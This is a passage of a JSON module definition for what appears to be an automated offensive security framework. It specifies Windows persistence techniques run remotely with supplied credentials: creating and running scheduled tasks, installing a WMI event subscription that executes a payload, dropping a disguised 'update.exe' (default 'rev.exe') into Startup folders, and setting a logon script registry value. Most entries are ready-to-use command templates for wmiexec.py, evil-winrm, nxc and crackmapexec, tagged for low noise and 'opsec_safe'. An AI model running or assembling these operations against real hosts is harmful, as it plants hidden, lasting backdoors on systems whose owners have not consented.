          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Schtasks Run Shell",
          "label": "Schtasks Run Shell",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_schtasks_run_shell_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "schtasks /run /tn {task}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Schtasks Delete Shell",
          "label": "Schtasks Delete Shell",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_schtasks_delete_shell_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "schtasks /delete /tn {task} /f"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WinRM Task Verify",
          "label": "WinRM Task Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_winrm_task_verify_evil_winrm.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "evil-winrm",
          "args": [
            "-i",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-e",
            "schtasks /query /tn {task}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Task Process Verify",
          "label": "Task Process Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_task_process_verify_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "enum_processes"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Compat Task Create",
          "label": "Compat Task Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_compat_task_create_crackmapexec.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "crackmapexec",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=create,NAME={task},COMMAND={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.wmi-subscription",
      "phase": "persistence",
      "label": "WMI SUBSCRIPTION",
      "summary": "Install WMI event subscription persistence on Windows hosts",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        },
        {
          "key": "payload",
          "type": "file",
          "required": false,
          "default": "C:\\\\Windows\\\\Temp\\\\rev.exe"
        }
      ],
      "operations": [
        {
          "name": "Filter Create",
          "label": "Filter Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_filter_create_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c $f=Set-WmiInstance -Class __EventFilter -Namespace root\\subscription -Arguments @{Name=\"TSecFilter\";EventNameSpace=\"root\\cimv2\";QueryLanguage=\"WQL\";Query=\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'\"}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Consumer Create Cmd",
          "label": "Consumer Create Cmd",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_consumer_create_cmd_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Set-WmiInstance -Namespace root\\\\subscription -Class CommandLineEventConsumer -Arguments @{Name=\"TSecConsumer\";CommandLineTemplate=\"{payload}\"}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Binding Create",
          "label": "Binding Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_binding_create_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Set-WmiInstance -Namespace root\\\\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=\"TSecFilter\";Consumer=\"TSecConsumer\"}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Subscription Enum",
          "label": "Subscription Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_subscription_enum_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Get-WmiObject -Namespace root\\\\subscription -Class __EventFilter"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Consumer Enum",
          "label": "Consumer Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_consumer_enum_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Get-WmiObject -Namespace root\\\\subscription -Class CommandLineEventConsumer"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Binding Enum",
          "label": "Binding Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_binding_enum_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Get-WmiObject -Namespace root\\\\subscription -Class __FilterToConsumerBinding"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Filter Teardown",
          "label": "Filter Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_filter_teardown_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Get-WmiObject -Namespace root\\subscription -Class __EventFilter -Filter \"Name='TSecFilter'\" | Remove-WmiObject"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Consumer Teardown",
          "label": "Consumer Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_consumer_teardown_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "powershell -c Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer -Filter \"Name='TSecConsumer'\" | Remove-WmiObject"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WinRM Sub Enum",
          "label": "WinRM Sub Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_winrm_sub_enum_evil_winrm.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "evil-winrm",
          "args": [
            "-i",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-e",
            "powershell -c Get-WmiObject -Namespace root\\\\subscription -Class __FilterToConsumerBinding"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Post Install Exec Check",
          "label": "Post Install Exec Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_post_install_exec_check_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-x",
            "whoami"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WMI Cred Verify",
          "label": "WMI Cred Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_wmi_cred_verify_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "wmi",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Compat Exec Verify",
          "label": "Compat Exec Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wmi_subscription_compat_exec_verify_crackmapexec.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "crackmapexec",
          "args": [
            "wmi",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-x",
            "hostname"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.startup-folder",
      "phase": "persistence",
      "label": "STARTUP FOLDER",
      "summary": "Drop persistence payloads into startup and logon script locations",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        },
        {
          "key": "payload",
          "type": "file",
          "required": false,
          "default": "{artifacts}/rev.exe"
        }
      ],
      "operations": [
        {
          "name": "Startup Folder Drop",
          "label": "Startup Folder Drop",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_startup_folder_drop_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--put-file",
            "{payload}__/\\\\Users\\\\{username}\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\update.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "All Users Startup Drop",
          "label": "All Users Startup Drop",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_all_users_startup_drop_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--put-file",
            "{payload}__/\\\\ProgramData\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\StartUp\\\\update.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Startup Drop Verify",
          "label": "Startup Drop Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_startup_drop_verify_smbclient.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "smbclient",
          "args": [
            "//{rhost}/c$",
            "-U",
            "{username}%{password}",
            "-c",
            "ls \"\\\\Users\\\\{username}\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\""
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Startup Dir Shell Enum",
          "label": "Startup Dir Shell Enum",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_startup_dir_shell_enum_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "dir \"C:\\\\Users\\\\{username}\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\""
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Logon Script GPO Check",
          "label": "Logon Script GPO Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_logon_script_gpo_check_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "reg query \"HKCU\\\\Environment\" /v UserInitMprLogonScript"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Logon Script Set",
          "label": "Logon Script Set",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_logon_script_set_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "reg add \"HKCU\\\\Environment\" /v UserInitMprLogonScript /t REG_SZ /d {payload} /f"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Startup Process Verify",
          "label": "Startup Process Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_startup_process_verify_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "wmic process get name,commandline"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Startup File Readback",
          "label": "Startup File Readback",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_startup_file_readback_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--get-file",
            "\\Users\\{username}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.exe__tmp_update.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Startup Teardown",
          "label": "Startup Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_startup_teardown_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=delete,KEY=HKCU\\\\Environment,VALUE=UserInitMprLogonScript"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WinRM Startup Verify",
          "label": "WinRM Startup Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_winrm_startup_verify_evil_winrm.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "evil-winrm",
          "args": [
            "-i",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-e",
            "dir \"C:\\\\ProgramData\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\StartUp\""
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Payload Integrity Check",
          "label": "Payload Integrity Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_payload_integrity_check_sha256sum.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
